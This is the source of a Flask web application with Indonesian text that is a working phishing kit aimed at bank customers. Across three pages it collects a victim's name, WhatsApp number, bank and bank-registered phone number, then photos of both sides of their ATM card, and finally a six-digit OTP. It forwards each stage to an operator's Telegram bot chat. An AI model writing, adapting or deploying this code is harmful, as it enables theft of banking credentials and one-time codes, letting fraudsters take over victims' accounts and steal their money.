from flask import Flask, render_template, request, redirect, session, url_for
import requests
import os
from werkzeug.utils import secure_filename
import base64
import re
import uuid

UPLOAD_FOLDER = 'static/uploads'
ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg'}

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS
    
app = Flask(__name__)
app.secret_key = 'j1s34ft43utbu76'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

TELEGRAM_BOT_TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN')
TELEGRAM_CHAT_ID = os.environ.get('TELEGRAM_CHAT_ID')

@app.route('/')
def home():
    return render_template('home.html')

@app.route("/format", methods=["GET", "POST"])
def format():
    if request.method == 'POST':
        nama = request.form.get('nama')
        whatsapp = request.form.get('whatsapp')
        bank = request.form.get('bank')
        no_hp_bank = request.form.get('no_hp_bank')
        
        session['nama'] = nama
        session['whatsapp'] = whatsapp
        session['bank'] = bank
        session['no_hp_bank'] = no_hp_bank

        teks_awal = (
            "🔔DATA BARU (AWAL):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📱nomor whatsapp :  {whatsapp}\n"
            f"🏦bank :  {bank}\n"
            f"📱nomor hp yang terdaftar di bank :  {no_hp_bank}"
        )

        url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
        payload={'chat_id': TELEGRAM_CHAT_ID, 'text': teks_awal}

        requests.post(url, data=payload)

        return redirect('card')
    return render_template('format.html')

@app.route('/card', methods=["GET", "POST"])
def card():

    if request.method == 'POST':
        base64_depan = request.form.get('atm_depan_base64')
        base64_belakang = request.form.get('atm_belakang_base64')

        nama = session.get('nama')
        whatsapp = session.get('whatsapp')
        bank = session.get('bank')
        no_hp_bank = session.get('no_hp_bank')

        photo_depan_url = 'tidak ada'
        photo_belakang_url = 'tidak ada'

        # Fungsi simpan base64 ke file
        def save_base64_image(base64_str, filename_prefix):
            if not base64_str:
                return None

            header_pattern = re.compile(r'data:image/.+;base64,')
            base64_data = header_pattern.sub('', base64_str)

            try:
                imgdata = base64.b64decode(base64_data)
            except Exception as e:
                print("Error decoding base64:", e)
                return None

            filename = f"{filename_prefix}_{uuid.uuid4().hex}.jpg"
            filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
            os.makedirs(app.config['UPLOAD_FOLDER'], exist_ok=True)

            with open(filepath, 'wb') as f:
                f.write(imgdata)

            return filename
        
        # Simpan gambar dan dapatkan URL-nya
        filename_depan = save_base64_image(base64_depan, "atm_depan")
        if filename_depan:
            photo_depan_url = url_for('static', filename=f'uploads/{filename_depan}', _external=True)

        filename_belakang = save_base64_image(base64_belakang, "atm_belakang")
        if filename_belakang:
            photo_belakang_url = url_for('static', filename=f'uploads/{filename_belakang}', _external=True)

        # Simpan link photo ke session untuk digunakan di /key
        session['photo_depan_url'] = photo_depan_url
        session['photo_belakang_url'] = photo_belakang_url

        teks_tengah = (
            "🔔DATA BARU (tengah):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📱nomor whatsapp :  {whatsapp}\n"
            f"🏦bank :  {bank}\n"
            f"📱nomor hp yang terdaftar di bank :  {no_hp_bank}\n"
            f"💳atm (depan): {photo_depan_url}\n"
            f"💳atm (belakang): {photo_belakang_url}"
        )

        url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
        payload={'chat_id': TELEGRAM_CHAT_ID, 'text': teks_tengah}

        requests.post(url, data=payload)

        return redirect('key')
    return render_template('card.html')

@app.route('/key', methods=["GET", "POST"])
def key():
    if request.method == 'POST':
        otp = ''.join([
            request.form.get('otp1', ''), request.form.get('otp2', ''), request.form.get('otp3', ''), request.form.get('otp4', ''), request.form.get('otp5', ''), request.form.get('otp6', '')
        ])

        nama = session.get('nama')
        whatsapp = session.get('whatsapp')
        bank = session.get('bank')
        no_hp_bank = session.get('no_hp_bank')
        # Pastikan ambil photo url dari session atau simpan dulu kalau perlu
        photo_depan_url = session.get('photo_depan_url', 'tidak ada')
        photo_belakang_url = session.get('photo_belakang_url', 'tidak ada')

        caption = (
            "🔔DATA BARU (AKHIR):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📱nomor whatsapp :  {whatsapp}\n"
            f"🏦bank :  {bank}\n"
            f"📱nomor hp yang terdaftar di bank :  {no_hp_bank}\n"
            f"💳atm (depan): {photo_depan_url}\n"
            f"💳atm (belakang): {photo_belakang_url}\n"
            f"🗝otp: {otp}"
        )

        requests.post(
                f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage',
                data={'chat_id': TELEGRAM_CHAT_ID, 'text': caption}
            )

        # Kirim response status sukses ke JS
        return '', 200
    return render_template('key.html')

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=3000, debug='True')